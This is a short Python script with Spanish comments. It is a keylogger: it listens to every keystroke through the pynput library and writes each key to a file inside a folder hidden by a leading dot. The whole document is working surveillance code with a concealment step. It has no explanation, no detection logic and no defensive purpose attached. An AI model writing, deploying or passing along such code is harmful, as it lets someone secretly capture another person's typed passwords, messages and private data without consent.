from pynput.keyboard import Listener
import os

# 1. Definir nombre de la carpeta oculta (con un punto al inicio)
folder_name = ".carpeta_oculta"

# 2. Crear la carpeta oculta
if not os.path.exists(folder_name):
    os.makedirs(folder_name)


# 3. Crear un archivo dentro de esa carpeta
file_path = os.path.join(folder_name, "archivo.txt")


def on_press(key):
    with open(file_path, "a") as f:
        try:
            f.write(f"{key.char}\n")
        except AttributeError:
            if key == key.space:
                f.write("[SPACE]\n")
            elif key == key.enter:
                f.write("\n")
            else:
                f.write(f"[{key}]\n")

with Listener(on_press=on_press) as listener:
    listener.join()

